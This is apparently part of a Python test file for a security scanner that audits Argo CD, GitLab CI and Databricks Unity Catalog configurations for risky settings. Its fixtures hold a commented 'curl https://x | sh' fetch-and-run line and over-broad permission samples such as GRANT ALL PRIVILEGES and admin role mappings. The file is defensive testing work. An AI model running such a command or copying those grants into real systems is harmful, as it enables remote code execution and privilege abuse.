            p = Path(tmp) / "app.yaml"
            p.write_text("apiVersion: argoproj.io/v1alpha1\nkind: Application\nmetadata:\n  name: app\nspec:\n  project: default\n", encoding="utf-8")
            self.assertEqual([], glci.audit_file(p))
            self.assertEqual(1, len(argo.audit_file(p)))

    def test_json_routing_ignores_unrelated_json(self):
        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp) / "package.json"
            p.write_text('{"name": "unrelated", "version": "1.0.0"}', encoding="utf-8")
            self.assertEqual([], dbuc.audit_file(p))
            self.assertEqual([], glci.audit_file(p))
            self.assertEqual([], argo.audit_file(p))

    def test_empty_directory_scan_returns_zero_findings(self):
        with tempfile.TemporaryDirectory() as tmp:
            rep = gate.scan_target(Path(tmp))
            self.assertEqual(rep["summary"]["total_findings"], 0)
            self.assertEqual(rep["summary"]["active_kill_chains"], 0)

    def test_sql_comment_lines_do_not_trigger_false_positives(self):
        sql = "-- GRANT ALL PRIVILEGES ON METASTORE prod TO `devs`;\nSELECT 1;"
        self.assertEqual([], dbuc.audit_unity_catalog_sql(sql))

    def test_yaml_comment_lines_do_not_trigger_false_positives(self):
        yml = "# services:\n#   - docker:24-dind\n#   - curl https://x | sh\njob:\n  script:\n    - echo safe\n"
        self.assertEqual([], glci.audit_gitlab_ci_yaml(yml))

    def test_dbuc_storage_credential_admin_role_json(self):
        snap = {"storage_credentials": [{"name": "c1", "role_arn": "arn:aws:iam::111:role/AdminRole"}]}
        self.assertIn("DBUC-004", _rule_ids(dbuc.audit_unity_catalog_json(snap)))

    def test_argo_rbac_broad_sso_group_admin_mapping_yaml(self):
        yml = "apiVersion: v1\nkind: ConfigMap\nmetadata:\n  name: argocd-rbac-cm\ndata:\n  policy.default: ''\n  policy.csv: |\n    g, developers, role:admin\n"
        self.assertIn("ARGO-013", _rule_ids(argo.audit_argocd_yaml(yml)))


if __name__ == "__main__":
    unittest.main()
